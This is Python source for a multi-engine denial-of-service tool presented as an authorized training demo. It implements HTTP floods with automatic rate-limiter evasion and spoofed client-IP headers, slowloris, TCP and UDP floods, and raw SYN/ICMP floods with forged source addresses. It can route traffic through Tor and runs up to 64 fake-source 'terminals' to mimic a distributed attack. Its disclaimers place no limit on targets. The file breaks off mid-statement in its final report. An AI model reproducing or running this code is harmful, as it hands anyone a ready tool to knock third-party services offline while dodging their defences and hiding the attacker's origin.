"""DoS / DDoS SIMULATOR - educational demonstration tool.

Used in the training camp to show students HOW DoS and DDoS attacks work, on
the camp website with the owner's written permission.

Engines (all thread-based, all stoppable, all monitored):
  http       - HTTP flood (GET/POST). Two engines:
                 * fast: raw-socket HTTP/1.1 with connection reuse + header
                   randomization (max throughput, http only)
                 * adaptive: httpx client with automatic rate-limiter evasion
                   (works on https too, sees responses)
  slowloris  - open many sockets, send partial HTTP headers, hold them open
               to exhaust the server's connection pool    [works without root]
  tcp        - TCP connect/handshake flood: open and hold full TCP sessions
                                                    [works without root]
  udp        - UDP datagram flood to the target port  [works without root]
  syn        - raw TCP SYN flood with optional source-IP spoofing [needs root]
  icmp       - raw ICMP echo flood                     [needs root]
  mixed      - http + slowloris + tcp at the same time

Every run:
  * streams live stats (packets/req sent, rate)
  * runs a monitor that probes the target, records latency AND downtime
  * logs an exact STOP time (auto / by user)
  * prints a final TARGET STATUS (UP / DEGRADED / DOWN) + educational notes

AUTHORIZED USE ONLY: this must only ever point at targets you own or have
written permission to test (the camp website). Unauthorized DDoS is illegal.
"""
import os
import random
import socket
import statistics
import struct
import subprocess
import sys
import threading
import time
from datetime import datetime
from pathlib import Path
from urllib.parse import urlparse

import httpx

from .base import is_root, safe_int, stream_subprocess

DEFAULT_UA = "HomandDDoS/2.0 (authorized training demo)"
UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Mobile Safari/537.36",
    "curl/8.7.1",
    "Go-http-client/2.0",
]
SPOOF_HEADERS = ["X-Forwarded-For", "X-Real-IP", "CF-Connecting-IP",
                 "True-Client-IP", "X-Client-IP"]

MAX_THREADS = 3000
MAX_DURATION = 3600
MAX_RATE = 500000
MAX_TERMINALS = 64
MAX_TOTAL_THREADS = 12000


def available():
    return True


def _rand_ip():
    return ".".join(str(random.randint(1, 255)) for _ in range(4))


def _rand_ip_fixed(seed):
    """Deterministic per-terminal fake source IP (sticky for that terminal)."""
    rnd = random.Random(seed * 7919)
    return ".".join(str(rnd.randint(1, 255)) for _ in range(4))


def _tor_available():
    try:
        s = socket.create_connection(("127.0.0.1", 9050), timeout=2)
        s.close()
        return True
    except Exception:  # noqa
        return False


def _open_sock(host, port, proxy=None, timeout=8):
    """TCP connection that goes through the Tor SOCKS proxy when `proxy` is set."""
    if proxy:
        import socks
        s = socks.socksocket()
        s.set_proxy(socks.SOCKS5, "127.0.0.1", 9050)
        s.connect((host, port))
        s.settimeout(None)
        return s
    s = socket.create_connection((host, port), timeout=timeout)
    s.settimeout(None)
    return s


def _now_str():
    return datetime.now().strftime("%H:%M:%S")


def _parse_proxies(raw):
    if not raw:
        return []
    return [p.strip() for p in raw.replace(",", "\n").splitlines() if p.strip()]


def _parse_target(params):
    """Return (host, port, scheme, path) from 'target' (host or URL) + port."""
    raw = str(params.get("target") or "").strip()
    port = safe_int(params.get("port"), 0, 0, 65535)
    scheme = "http"
    path = "/"
    host = raw
    if "://" in raw:
        try:
            p = urlparse(raw)
            scheme = p.scheme or "http"
            host = p.hostname or ""
            port = port or (p.port or (443 if scheme == "https" else 80))
            path = p.path or "/"
        except Exception:  # noqa
            pass
    if not host:
        return None
    if ":" in host and host.count(":") == 1 and not host.startswith("["):
        h, _, ps = host.partition(":")
        if ps.isdigit():
            host, port = h, (port or int(ps))
        else:
            host = h
    if not port:
        port = 443 if scheme == "https" else 80
    return host, port, scheme, path


# ------------------------------------------------------------------ engines
def _http_flood(jid, stop, job, tasks, cfg):
    """L7 HTTP flood with ADAPTIVE rate-limit bypass.

    Detects when the target's rate limiter starts blocking us (429/403/503)
    and automatically escalates evasion level until it stops being blocked:

      L0  plain requests
      L1  + rotate User-Agent + spoof X-Forwarded-For / X-Real-IP / CF-Connecting-IP
      L2  + random query string + cache-bust headers + random Referer + occasional POST
      L3  + fresh connection every request + random cookie + random path segments
    """
    base = f"{cfg['scheme']}://{cfg['host']}:{cfg['port']}{cfg['path']}"
    method = cfg["method"]
    conc = cfg["threads"]
    rate = cfg["rate"]
    proxies = cfg["proxies"]
    term_proxy = cfg.get("proxy")
    started = time.time()
    sent = [0]
    blocked = [0]
    level = [0]
    lock = threading.Lock()

    EVASION = {
        1: ("L1: UA rotation + IP-spoofing headers (X-Forwarded-For etc.)", True),
        2: ("L2: + query-string cache-busting + random headers/Referer + mixed methods", True),
        3: ("L3: + fresh connection per request + random cookies + random path segments", True),
    }

    def build_url(extra_path=False):
        u = base
        if level[0] >= 2:
            u += ("&" if "?" in u else "?") + f"_={random.randint(0, 10 ** 9)}"
        if extra_path and level[0] >= 3:
            u += "/" + str(random.randint(0, 9999))
        return u

    def build_headers():
        hdrs = {}
        sticky = cfg.get("sticky_ip")
        if level[0] >= 1 or sticky:
            hdrs["User-Agent"] = random.choice(UA_POOL)
            ip = sticky or _rand_ip()
            for name in SPOOF_HEADERS:
                hdrs[name] = ip
        else:
            hdrs["User-Agent"] = DEFAULT_UA
        if level[0] >= 2:
            hdrs["Cache-Control"] = "no-cache"
            hdrs["Pragma"] = "no-cache"
            hdrs["X-Request-ID"] = f"{random.randint(0, 10 ** 12):012x}"
            hdrs["X-Forwarded-Proto"] = random.choice(["http", "https"])
            hdrs["Referer"] = random.choice(
                ["https://google.com/", "https://www.facebook.com/", "https://t.co/",
                 "https://duckduckgo.com/", base.rsplit("/", 1)[0] + "/"])
        if level[0] >= 3:
            hdrs["Connection"] = "close"
            hdrs["Cookie"] = f"session={random.randint(0, 10 ** 10)}; " \
                             f"visitor={random.randint(0, 10 ** 10)}"
        return hdrs

    def _proxy(idx):
        return (proxies[idx % len(proxies)] if proxies else term_proxy)

    def worker(idx):
        try:
            client = httpx.Client(headers={"Accept": "*/*"}, timeout=10,
                                  verify=False, follow_redirects=False,
                                  trust_env=False,
                                  proxy=_proxy(idx))
        except Exception:  # noqa
            return
        try:
            while not stop.is_set():
                try:
                    if level[0] >= 3:
                        # fresh connection every request defeats keep-alive rate limiters
                        client.close()
                        client = httpx.Client(headers={"Accept": "*/*"}, timeout=10,
                                              verify=False, follow_redirects=False,
                                              trust_env=False,
                                              proxy=_proxy(idx))
                    u = build_url(extra_path=(level[0] >= 3))
                    hdrs = build_headers()
                    use_post = method == "POST" or (level[0] >= 2 and random.random() < 0.2)
                    if use_post:
                        r = client.post(u, headers=hdrs,
                                        content=("a=b&token=" + str(random.randint(0, 10 ** 8))).encode())
                    else:
                        r = client.get(u, headers=hdrs)
                    with lock:
                        sent[0] += 1
                        if r.status_code in (429, 403, 503):
                            blocked[0] += 1
                except Exception:  # noqa
                    with lock:
                        sent[0] += 1
                if rate:
                    _pace(lock, sent, started, rate)
        finally:
            try:
                client.close()
            except Exception:  # noqa
                pass

    def watcher():
        # detect the rate limiter and escalate until we are not blocked
        while not stop.is_set():
            time.sleep(2)
            if stop.is_set():
                break
            with lock:
                n = sent[0]
                b = blocked[0]
            if n < 10:
                continue
            ratio = b / n
            if ratio >= 0.25 and level[0] < 3:
                with lock:
                    level[0] += 1
                    cur = level[0]
                tasks.log(jid, f"[!] Rate limiter detected ({ratio * 100:.0f}% blocked) - "
                               f"escalating evasion: {EVASION[cur][0]}\n")
                with lock:
                    blocked[0] = 0
                    sent[0] = 0
            elif ratio < 0.1 and level[0] > 0:
                # we are getting through again - keep current level, just report
                pass
        if level[0] > 0:
            tasks.log(jid, f"[*] Final evasion level: L{level[0]} "
                           f"({[v[0] for v in EVASION.values()][level[0] - 1]})\n")

    threads = [threading.Thread(target=worker, args=(i,), daemon=True)
               for i in range(conc)]
    wt = threading.Thread(target=watcher, daemon=True)
    for t in threads:
        t.start()
    wt.start()
    _log_timeline(jid, stop, job, tasks, cfg, sent, started, "HTTP flood", threads, lock=lock)
    wt.join(timeout=3)


def _http_flood_fast(jid, stop, job, tasks, cfg):
    """L7 HTTP flood with MAXIMUM throughput (raw sockets, http only).

    Keep-alive pipelining: each worker opens ONE socket and blasts a batch of
    pipelined randomized requests back-to-back (no response parsing), reusing
    the connection until the server's buffers fill, then reconnects. Because
    every request must be parsed by the app server, this saturates its CPU
    with far fewer connections than a naive connect-per-request flood.
    """
    host, port = cfg["host"], cfg["port"]
    path = cfg["path"]
    method = cfg["method"]
    conc = cfg["threads"]
    rate = cfg["rate"]
    started = time.time()
    sent = [0]
    lock = threading.Lock()
    sticky = cfg.get("sticky_ip")
    use_hdrs = cfg["spoof_hdrs"] or bool(sticky)

    PIPELINE = 8       # pipelined requests per sendall
    MAX_PER_CONN = 256  # reconnect before this many requests on one socket

    def build_req():
        u = path
        u += ("&" if "?" in u else "?") + f"_={random.randint(0, 10 ** 9)}"
        if random.random() < 0.4:
            u += "/" + str(random.randint(0, 9999))
        m = method
        extra = ""
        body = ""
        if m == "POST" or random.random() < 0.15:
            m = "POST"
            body = f"a=b&token={random.randint(0, 10 ** 8)}"
            extra = f"Content-Length: {len(body)}\r\n"
        hdrs = (f"User-Agent: {random.choice(UA_POOL)}\r\n"
                f"Accept: */*\r\n"
                f"Accept-Language: en-US,en;q=0.9\r\n"
                f"Cache-Control: no-cache\r\n"
                f"Pragma: no-cache\r\n"
                f"X-Request-ID: {random.randint(0, 10 ** 12):012x}\r\n"
                f"Referer: {random.choice(['https://google.com/', 'https://www.facebook.com/', 'https://t.co/', 'https://duckduckgo.com/'])}\r\n")
        if use_hdrs:
            ip = sticky or _rand_ip()
            hdrs += "".join(f"{n}: {ip}\r\n" for n in SPOOF_HEADERS)
        return (f"{m} {u} HTTP/1.1\r\n"
                f"Host: {host}:{port}\r\n"
                f"{hdrs}{extra}"
                f"Connection: keep-alive\r\n\r\n{body}").encode()

    def worker():
        s = None
        conn_count = 0
        while not stop.is_set():
            try:
                if s is None:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(3)
                    s.connect((host, port))
                    conn_count = 0
                batch = b"".join(build_req() for _ in range(PIPELINE))
                s.sendall(batch)
                with lock:
                    sent[0] += PIPELINE
                conn_count += PIPELINE
                if conn_count >= MAX_PER_CONN:
                    try:
                        s.recv(4096)
                    except Exception:  # noqa
                        pass
                    s.close()
                    s = None
                if rate:
                    _pace(lock, sent, started, rate)
            except Exception:  # noqa
                if s is not None:
                    try:
                        s.close()
                    except Exception:  # noqa
                        pass
                    s = None
            if job.get("cancel"):
                stop.set()

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(conc)]
    for t in threads:
        t.start()
    _log_timeline(jid, stop, job, tasks, cfg, sent, started,
                  "HTTP flood (MAX POWER)", threads, lock=lock)


def _slowloris(jid, stop, job, tasks, cfg):
    host, port = cfg["host"], cfg["port"]
    conc = cfg["threads"]
    rate = cfg["rate"]
    started = time.time()
    sent = [0]
    lock = threading.Lock()
    sockets = []

    def worker():
        while not stop.is_set():
            s = None
            try:
                s = _open_sock(host, port, proxy=cfg.get("proxy"))
                extra = ""
                if cfg["spoof_hdrs"]:
                    ip = cfg.get("sticky_ip") or _rand_ip()
                    extra = ("X-Forwarded-For: " + ip + "\r\n"
                             "X-Real-IP: " + ip + "\r\n")
                req = (f"GET {cfg['path']} HTTP/1.1\r\n"
                       f"Host: {host}\r\n"
                       f"User-Agent: {random.choice(UA_POOL) if cfg['ua_rotate'] else DEFAULT_UA}\r\n"
                       f"Accept: */*\r\n" + extra)
                s.sendall(req.encode())  # NOTE: no trailing \r\n -> connection stays open
                with lock:
                    sockets.append(s)
                    sent[0] += 1
                    if len(sockets) > cfg["max_sockets"]:
                        old = sockets.pop(0)
                        try:
                            old.close()
                        except Exception:  # noqa
                            pass
                if rate:
                    _pace(lock, sent, started, rate)
                time.sleep(random.uniform(8, 14))
            except Exception:  # noqa
                if s is not None:
                    try:
                        s.close()
                    except Exception:  # noqa
                        pass
            time.sleep(0.05)
            if job.get("cancel"):
                stop.set()

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(conc)]
    for t in threads:
        t.start()
    _log_timeline(jid, stop, job, tasks, cfg, sent, started, "Slowloris", threads, socket_holder=sockets, lock=lock)


def _tcp_flood(jid, stop, job, tasks, cfg):
    host, port = cfg["host"], cfg["port"]
    conc = cfg["threads"]
    rate = cfg["rate"]
    started = time.time()
    sent = [0]
    lock = threading.Lock()

    def worker():
        while not stop.is_set():
            s = None
            try:
                s = _open_sock(host, port, proxy=cfg.get("proxy"))
                try:
                    s.sendall(b"\x00" * 512 + random.randbytes(128))
                except Exception:  # noqa
                    pass
                time.sleep(random.uniform(0.02, 0.2))  # hold the session
                with lock:
                    sent[0] += 1
                if rate:
                    _pace(lock, sent, started, rate)
            except Exception:  # noqa
                pass
            finally:
                if s is not None:
                    try:
                        s.close()
                    except Exception:  # noqa
                        pass
            if job.get("cancel"):
                stop.set()

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(conc)]
    for t in threads:
        t.start()
    _log_timeline(jid, stop, job, tasks, cfg, sent, started, "TCP connect flood", threads, lock=lock)


def _pace(lock, sent, started, rate):
    """Lightweight token-bucket so we do not exceed `rate` packets/sec."""
    with lock:
        n = sent[0]
    if n <= 0:
        return
    el = time.time() - started
    target = rate * el
    if n > target:
        time.sleep((n - target) / rate)


def _checksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return (~s) & 0xFFFF


def _raw_syn(sock, host, port, spoof, sock_id, src_ip=None):
    src = src_ip or (".".join(str(random.randint(1, 254)) for _ in range(4)) if spoof else "0.0.0.0")
    dst_ip = socket.gethostbyname(host)
    seq = random.randint(0, 0xFFFFFFFF)
    tcp = struct.pack("!HHIIBBHHH", random.randint(1024, 65535), port,
                      seq, 0, (5 << 4), 0x02, 65535, 0, 0)
    pseudo = socket.inet_aton(src) + socket.inet_aton(dst_ip) + struct.pack("!BBH", 0, 6, len(tcp))
    tcp = tcp[:16] + struct.pack("!H", _checksum(pseudo + tcp)) + tcp[18:]
    ident = random.randint(0, 0xFFFF)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp), ident, 0x4000,
                     64, 6, 0, socket.inet_aton(src), socket.inet_aton(dst_ip))
    sock.sendto(ip + tcp, (dst_ip, port))


def _raw_udp(sock, host, port, spoof, size, src_ip=None):
    src = src_ip or (".".join(str(random.randint(1, 254)) for _ in range(4)) if spoof else "0.0.0.0")
    dst_ip = socket.gethostbyname(host)
    data = random.randbytes(max(64, min(size, 1400)))
    udp = struct.pack("!HHHH", random.randint(1024, 65535), port, 8 + len(data), 0) + data
    pseudo = socket.inet_aton(src) + socket.inet_aton(dst_ip) + struct.pack("!BBH", 0, 17, len(udp))
    udp = udp[:6] + struct.pack("!H", _checksum(pseudo + udp)) + udp[8:]
    ident = random.randint(0, 0xFFFF)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(udp), ident, 0x4000,
                     64, 17, 0, socket.inet_aton(src), socket.inet_aton(dst_ip))
    sock.sendto(ip + udp, (dst_ip, port))


def _raw_icmp(sock, host, seq):
    dst_ip = socket.gethostbyname(host)
    data = random.randbytes(64)
    pkt = struct.pack("!BBHHH", 8, 0, 0, random.randint(1, 65535), seq) + data
    pkt = pkt[:2] + struct.pack("!H", _checksum(pkt)) + pkt[4:]
    sock.sendto(pkt, (dst_ip, 0))


def _raw_flood(jid, stop, job, tasks, cfg, kind):
    host, port = cfg["host"], cfg["port"]
    spoof = cfg["spoof_src"]
    rate = cfg["rate"]
    # raw sendto is kernel-fast; a handful of sender threads is all the NIC
    # needs. Do NOT spawn thousands of raw threads.
    raw_threads = max(1, min(cfg["threads"], 8))
    proto = {"syn": socket.IPPROTO_TCP, "udp": socket.IPPROTO_UDP,
             "icmp": socket.IPPROTO_ICMP}[kind]
    if not is_root():
        sudo_password = job.get("_sudo")
        if not sudo_password:
            tasks.log(jid, f"[!] {kind.upper()} needs root (raw sockets). The app is not "
                           f"running as root. Enter your sudo password in the run form "
                           f"(shown for this attack type) to run it elevated, or use "
                           f"http / slowloris / tcp / udp which need no root.\n")
            return
        helper = Path(__file__).with_name("ddos_raw_helper.py")
        sticky = cfg.get("sticky_ip") or "0"
        cmd = [sys.executable, str(helper), kind, host, str(port),
               str(rate), str(cfg["duration"]), "1" if spoof else "0", sticky,
               str(raw_threads)]
        tasks.log(jid, f"[*] {kind.upper()} flood needs root - running the "
                       "privileged engine via sudo...\n")
        stream_subprocess(jid, job, tasks, cmd, sudo_password=sudo_password)
        return
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, proto)
    except PermissionError:
        tasks.log(jid, f"[!] {kind.upper()} needs root (raw sockets). Run the app with sudo, "
                       f"or use http/slowloris/tcp/udp which do not need root.\n")
        return
    started = time.time()
    sent = [0]
    lock = threading.Lock()
    sticky = cfg.get("sticky_ip")

    def worker():
        seq = 0
        while not stop.is_set():
            try:
                if kind == "syn":
                    _raw_syn(sock, host, port, spoof, seq, src_ip=sticky)
                elif kind == "udp":
                    _raw_udp(sock, host, port, spoof, cfg["udp_size"], src_ip=sticky)
                else:
                    _raw_icmp(sock, host, seq)
                seq += 1
                with lock:
                    sent[0] += 1
                if rate:
                    _pace(lock, sent, started, rate)
            except Exception:  # noqa
                time.sleep(0.01)
            if job.get("cancel"):
                stop.set()

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(raw_threads)]
    for t in threads:
        t.start()
    _log_timeline(jid, stop, job, tasks, cfg, sent, started,
                  f"RAW {kind.upper()} flood (spoof={'ON' if spoof else 'OFF'})",
                  threads, raw_sock=sock, lock=lock)


def _udp_flood(jid, stop, job, tasks, cfg):
    """Plain UDP datagram flood - works WITHOUT root (uses SOCK_DGRAM)."""
    host, port = cfg["host"], cfg["port"]
    conc, rate = cfg["threads"], cfg["rate"]
    started = time.time()
    sent = [0]
    lock = threading.Lock()

    def worker():
        while not stop.is_set():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.sendto(random.randbytes(random.randint(64, 1400)), (host, port))
                s.close()
                with lock:
                    sent[0] += 1
                if rate:
                    _pace(lock, sent, started, rate)
            except Exception:  # noqa
                time.sleep(0.01)
            if job.get("cancel"):
                stop.set()

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(conc)]
    for t in threads:
        t.start()
    _log_timeline(jid, stop, job, tasks, cfg, sent, started,
                  "UDP FLOOD (plain sockets, no root)", threads, lock=lock)


# ------------------------------------------------------------------ shared
def _log_timeline(jid, stop, job, tasks, cfg, counter, started, engine, threads,
                  socket_holder=None, raw_sock=None, lock=None):
    lock = lock or _l
    duration = cfg["duration"]
    tag = cfg.get("term_label")
    last = [0]
    while not stop.is_set() and (duration <= 0 or (time.time() - started) < duration):
        time.sleep(1)
        if job.get("cancel"):
            stop.set()
            break
        with lock:
            n = counter[0]
        if n - last[0] >= 50 or (n == 0 and time.time() - started > 3):
            hdr = f"[{tag} " if tag else "["
            tasks.log(jid, f"  {hdr}{time.time() - started:5.1f}s] {n:,} sent "
                           f"({n / max(time.time() - started, 0.01):.0f}/s)\n")
            last[0] = n
    stop.set()
    deadline = time.time() + 2
    for t in threads:
        remaining = deadline - time.time()
        if remaining <= 0:
            break
        t.join(timeout=remaining)
    if socket_holder is not None:
        with lock:
            socks = list(socket_holder)
            socket_holder.clear()
        for s in socks:
            try:
                s.close()
            except Exception:  # noqa
                pass
    if raw_sock is not None:
        try:
            raw_sock.close()
        except Exception:  # noqa
            pass


_l = threading.Lock()  # module-level fallback lock for _log_timeline


def _percentile(values, p):
    if not values:
        return 0.0
    s = sorted(values)
    k = int(round((len(s) - 1) * p / 100))
    return s[k]


def _probe(host, port, scheme, path):
    """One availability probe. Returns (ok, latency_ms).

    http uses a raw HTTP GET (no library overhead, exact round-trip time);
    https needs a TLS handshake so it uses httpx.
    """
    if scheme == "https":
        try:
            t0 = time.time()
            with httpx.Client(verify=False, timeout=3) as c:
                r = c.get(f"https://{host}:{port}{path}")
            return r.status_code < 500, (time.time() - t0) * 1000
        except Exception:  # noqa
            return False, 0.0
    try:
        t0 = time.time()
        s = socket.create_connection((host, port), timeout=3)
        s.settimeout(3)
        s.sendall(f"GET {path} HTTP/1.1\r\nHost: {host}:{port}\r\n"
                  "Connection: close\r\n\r\n".encode())
        got = b""
        while len(got) < 64:
            chunk = s.recv(1024)
            if not chunk:
                break
            got += chunk
        s.close()
        return True, (time.time() - t0) * 1000
    except Exception:  # noqa
        return False, 0.0


def _monitor(stop, cfg, report):
    """Probe the target; record latency samples, first-down and recovery."""
    host, port = cfg["host"], cfg["port"]
    scheme = cfg.get("scheme", "http")
    path = cfg.get("path", "/")
    down_since = [None]
    latencies = []
    last_log = [0.0]
    while not stop.is_set():
        ok, lat = _probe(host, port, scheme, path)
        now = time.time()
        if ok:
            if lat > 0:
                latencies.append(lat)
            if down_since[0] is not None:
                report["recovered"] = True
                report["down_seconds"].append((down_since[0], now - down_since[0]))
                down_since[0] = None
        else:
            if down_since[0] is None:
                down_since[0] = now
                report["first_down"] = now
        if now - last_log[0] >= 10 and latencies:
            last_log[0] = now
            report["latencies"] = latencies[-60:]
        time.sleep(0.5)
    if down_since[0] is not None:
        report["down_seconds"].append((down_since[0], time.time() - down_since[0]))
    if latencies:
        report["avg_latency"] = statistics.mean(latencies)
        report["max_latency"] = max(latencies)
        report["p95_latency"] = _percentile(latencies, 95)
        report["samples"] = len(latencies)


# ------------------------------------------------------------------ entry
def run(jid, job, tasks, params):
    tasks.log(jid, "\n" + "=" * 64 + "\n" +
                   "  DoS / DDoS SIMULATOR - authorized training demo\n" +
                   "=" * 64 + "\n")
    tasks.log(jid, "[!] AUTHORIZED USE ONLY - the camp owner gave permission "
                   "for THIS target only.\n")

    parsed = _parse_target(params)
    if not parsed:
        tasks.log(jid, "[!] Missing or invalid target (host or URL).\n")
        return
    host, port, scheme, path = parsed
    atk = str(params.get("atk_type") or "mixed").lower()
    duration = safe_int(params.get("duration"), 600, 0, MAX_DURATION)
    threads = safe_int(params.get("concurrency"), 500, 1, MAX_THREADS)
    rate = safe_int(params.get("rate"), 0, 0, MAX_RATE)
    method = str(params.get("method") or "GET").upper()[:7]
    ua_rotate = params.get("ua_mode", "rotate") == "rotate"
    spoof_hdrs = bool(params.get("spoof_ip", True))
    spoof_src = bool(params.get("spoof_src", True))
    proxies = _parse_proxies(str(params.get("proxy_list") or ""))
    n_sources = safe_int(params.get("sources"), 64, 1, MAX_TERMINALS)
    source_mode = str(params.get("source_mode") or "spoof").lower()
    if source_mode not in ("none", "spoof", "tor"):
        source_mode = "spoof"
    if atk not in ("http", "slowloris", "tcp", "udp", "syn", "icmp", "mixed"):
        tasks.log(jid, f"[!] Unknown attack type '{atk}'. Choose: http, slowloris, tcp, udp, syn, icmp, mixed.\n")
        return
    engine = str(params.get("engine") or "auto").lower()
    if engine not in ("auto", "fast", "adaptive"):
        engine = "auto"
    if atk in ("slowloris", "tcp", "udp", "syn", "icmp"):
        engine = "fast"

    if source_mode == "tor" and atk in ("syn", "icmp", "udp", "mixed"):
        tasks.log(jid, "[!] Tor mode only carries TCP traffic, so it works with "
                       "'http', 'slowloris' or 'tcp' (not raw UDP/SYN/ICMP).\n")
        return
    if source_mode == "tor" and not _tor_available():
        tasks.log(jid, "[!] Tor is not running on 127.0.0.1:9050 - start it first "
                       "(`tor` or `sudo systemctl start tor`).\n")
        return

    # scale per-engine concurrency so many terminals never spawn tens of
    # thousands of threads and crash the app
    n_engines = {"http": 1, "slowloris": 1, "tcp": 1, "udp": 1, "syn": 1,
                 "icmp": 1, "mixed": 6}[atk]
    total_threads = n_sources * n_engines * threads
    if total_threads > MAX_TOTAL_THREADS:
        scaled = max(1, int(threads * MAX_TOTAL_THREADS / total_threads))
        tasks.log(jid, f"[*] {n_sources} terminals x {n_engines} engines x {threads} threads "
                       f"= {total_threads} threads - over the safe cap. Scaling concurrency "
                       f"to {scaled} per engine (total ~{n_sources * n_engines * scaled:,}).\n")
        threads = scaled

    cfg = {"host": host, "port": port, "scheme": scheme, "path": path,
           "method": method, "threads": threads, "rate": rate,
           "ua_rotate": ua_rotate, "spoof_hdrs": spoof_hdrs,
           "spoof_src": spoof_src, "proxies": proxies,
           "engine": engine,
           "duration": duration, "max_sockets": max(threads * 8, 1024),
           "udp_size": 512}

    terminals = []
    for i in range(n_sources):
        t = dict(cfg)
        t["term_id"] = i + 1
        t["term_label"] = f"T{i + 1}"
        if source_mode == "spoof":
            t["sticky_ip"] = _rand_ip_fixed(i + 1)
            if atk in ("http", "slowloris", "mixed"):
                t["spoof_hdrs"] = True
            if atk in ("syn", "udp", "icmp", "mixed"):
                t["spoof_src"] = True
        elif source_mode == "tor":
            t["proxy"] = "socks5://127.0.0.1:9050"
        terminals.append(t)

    engine_names = {"http": "HTTP FLOOD", "slowloris": "SLOWLORIS",
                    "tcp": "TCP CONNECT FLOOD", "udp": "UDP FLOOD",
                    "syn": "TCP SYN FLOOD", "icmp": "ICMP FLOOD",
                    "mixed": "MIXED (http + slowloris + tcp)"}
    tasks.log(jid, f"[*] Target: {host}:{port} ({scheme}{path}) | "
                   f"attack: {engine_names[atk]}\n")
    if atk in ("http", "mixed"):
        eng_label = {"auto": "auto", "fast": "MAX POWER (raw sockets)",
                     "adaptive": "adaptive httpx (https safe)"}[engine]
        tasks.log(jid, f"[*] HTTP engine: {eng_label}\n")
    tasks.log(jid, f"[*] Plan: duration {duration}s | threads {threads} | "
                   f"rate cap {rate}/s" + (f" | proxies: {len(proxies)}" if proxies else "") +
                   f" | terminals: {len(terminals)} ({source_mode})\n")
    extras = []
    if ua_rotate:
        extras.append("UA rotation")
    if spoof_hdrs:
        extras.append("X-Forwarded-For spoofing")
    if spoof_src:
        extras.append("source-IP spoofing")
    if extras:
        tasks.log(jid, "[*] Evasion modes: " + ", ".join(extras) + "\n")
    if len(terminals) > 1:
        tasks.log(jid, f"[*] Launching {len(terminals)} background terminals one by one "
                       f"({atk.upper()} on separate sources). Watch them come online "
                       "below as the flood starts.\n")
    else:
        src = terminals[0].get("sticky_ip") or (terminals[0].get("proxy") and "Tor exit node") or "default source"
        tasks.log(jid, f"[*] Source: {src}\n")
    tasks.log(jid, "[*] Monitoring target availability...\n")

    stop = threading.Event()
    report = {"first_down": None, "recovered": False, "down_seconds": []}
    mon = threading.Thread(target=_monitor, args=(stop, cfg, report), daemon=True)
    mon.start()
    started = time.time()

    def start_engines(t, progress=None):
        engs = []
        if atk in ("http", "mixed"):
            use_fast = t.get("engine") == "fast" or (
                t.get("engine") == "auto" and t["scheme"] == "http")
            if use_fast:
                engs.append(lambda: _http_flood_fast(jid, stop, job, tasks, t))
            else:
                engs.append(lambda: _http_flood(jid, stop, job, tasks, t))
        if atk in ("tcp", "mixed"):
            engs.append(lambda: _tcp_flood(jid, stop, job, tasks, t))
        if atk in ("slowloris", "mixed"):
            engs.append(lambda: _slowloris(jid, stop, job, tasks, t))

        def raw(kind):
            def fn():
                if kind == "udp" and not is_root() and not t["spoof_src"]:
                    _udp_flood(jid, stop, job, tasks, t)
                else:
                    _raw_flood(jid, stop, job, tasks, t, kind)
            return fn

        if atk in ("syn", "icmp"):
            engs.append(raw(atk))
        if atk == "udp":
            engs.append(raw("udp"))
        if atk == "mixed":
            for k in ("syn", "udp", "icmp"):
                engs.append(raw(k))

        if atk == "mixed":
            tasks.log(jid, f"[*] {t['term_label']}: MIXED attack launching ALL layers "
                           "simultaneously (L7 HTTP + Slowloris, L4 TCP + UDP, "
                           "L3 SYN + ICMP)...\n")
        threads = [threading.Thread(target=fn, daemon=True) for fn in engs]
        for x in threads:
            x.start()
        if progress is not None:
            with _l:
                progress["active"] += 1
                n = progress["active"]
            src = t.get("sticky_ip") or (t.get("proxy") and "Tor exit node") or "default source"
            tasks.log(jid, f"    [OK] {t['term_label']} online ({n}/{progress['total']}) "
                           f"- attacking from {src}\n")
        for x in threads:
            x.join()

    term_threads = []
    progress = {"active": 0, "total": len(terminals)}
    for t in terminals:
        if job.get("cancel"):
            tasks.log(jid, "[!] Cancelled - not launching remaining terminals.\n")
            break
        th = threading.Thread(target=start_engines, args=(t, progress), daemon=True)
        th.start()
        term_threads.append(th)
        time.sleep(0.12)
    for th in term_threads:
        th.join()

    stop.set()
    mon.join(timeout=3)
    elapsed = time.time() - started
    stopped_by_user = bool(job.get("cancel"))

    # ---- final report ----
    tasks.log(jid, "\n" + "=" * 64 + "\n")
    if stopped_by_user:
        tasks.log(jid, f"[!] ATTACK STOPPED BY YOU at {_now_str()} "
                       f"(after {elapsed:.1f}s)\n")
    else:
        tasks.log(jid, f"[*] Attack ended automatically at {_now_str()} "
                       f"after {elapsed:.1f}s\n")
    tasks.log(jid, "=" * 64 + "\n")
    tasks.log(jid, f"TARGET STATUS\n{'=' * 64}\n")
    if report["first_down"] is None:
        lat = report.get("avg_latency")
        if lat is not None:
            tasks.log(jid, f"[+] Target never went down.\n")
            if report.get("max_latency", 0) > 1000 or report.get("p95_latency", 0) > 500:
                tasks.log(jid, f"[!] But it was visibly SLOWED - response time spiked "
                               f"(avg {lat:.0f}ms, p95 {report['p95_latency']:.0f}ms, "
